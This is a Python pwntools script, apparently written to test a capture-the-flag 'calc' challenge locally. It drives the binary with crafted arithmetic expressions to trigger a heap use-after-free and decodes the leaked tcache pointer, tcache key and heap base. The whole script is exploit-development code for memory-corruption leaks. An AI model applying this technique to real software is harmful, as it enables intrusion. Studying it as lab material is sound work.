#!/usr/bin/env python3
"""
Local testing with detailed analysis
"""
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    # Disable ASLR for testing
    p = process('./calc/chall', aslr=False)

    log.info("=== Testing UAF with ASLR disabled ===")

    # Test 1: Basic UAF
    log.info("\n[Test 1] Basic UAF: '3' then '1+2+3'")
    send_expr(p, "3")
    r = send_expr(p, "1+2+3")
    log.info(f"Result: {r}")

    if r != 6:
        leaked = to_unsigned_128(r - 3)
        low = leaked & ((1 << 64) - 1)
        high = (leaked >> 64) & ((1 << 64) - 1)
        log.success(f"UAF leak:")
        log.info(f"  Full: {hex(leaked)}")
        log.info(f"  Low 64 (mangled next): {hex(low)}")
        log.info(f"  High 64 (tcache key): {hex(high)}")
        log.info(f"  Heap base estimate: {hex(low << 12)}")

    # Test 2: Multiple UAFs to see pattern
    log.info("\n[Test 2] Second UAF attempt")
    # After first UAF: indices used: 0(3), 1(1+2+3), 2(1+2)
    # Cap should be 4, size=3
    # Try "4+5+3":
    # - main: getMemo("4+5+3") -> adds at 3, size=4, cap=4
    # - evalAtom: getMemo("3") -> 0, ref
    #            getMemo("4+5") -> 4, cap 4->8, UAF!

    r = send_expr(p, "4+5+3")
    log.info(f"'4+5+3' -> {r}")
    if r != 12:  # 4+5+3=12
        leaked = to_unsigned_128(r - 9)  # 4+5=9
        log.success(f"Second UAF!")
        log.info(f"  Leaked: {hex(leaked)}")

    # Test 3: Keep growing and triggering UAF
    log.info("\n[Test 3] Growing capacity")

    # Fill more to reach cap=16
    for i in range(6, 16):
        send_expr(p, str(i))

    # Now try UAF at cap=16
    # size should be around 12-14, cap=16
    # Need size=15, so add more
    send_expr(p, "50")
    send_expr(p, "51")
    send_expr(p, "52")

    # size=15, cap=16? Let's try
    r = send_expr(p, "60+70+50")
    log.info(f"'60+70+50' -> {r}")
    expected = 60 + 70 + 50  # 180
    if r != expected:
        leaked = to_unsigned_128(r - 130)
        log.success(f"UAF at higher cap!")
        low = leaked & ((1 << 64) - 1)
        high = (leaked >> 64) & ((1 << 64) - 1)
        log.info(f"  Low: {hex(low)}")
        log.info(f"  High: {hex(high)}")

    # Check for libc-like values
    log.info("\n[Analysis] Looking for libc pointers...")
    # Try a few more expressions to see patterns

    p.close()

if __name__ == '__main__':
    main()
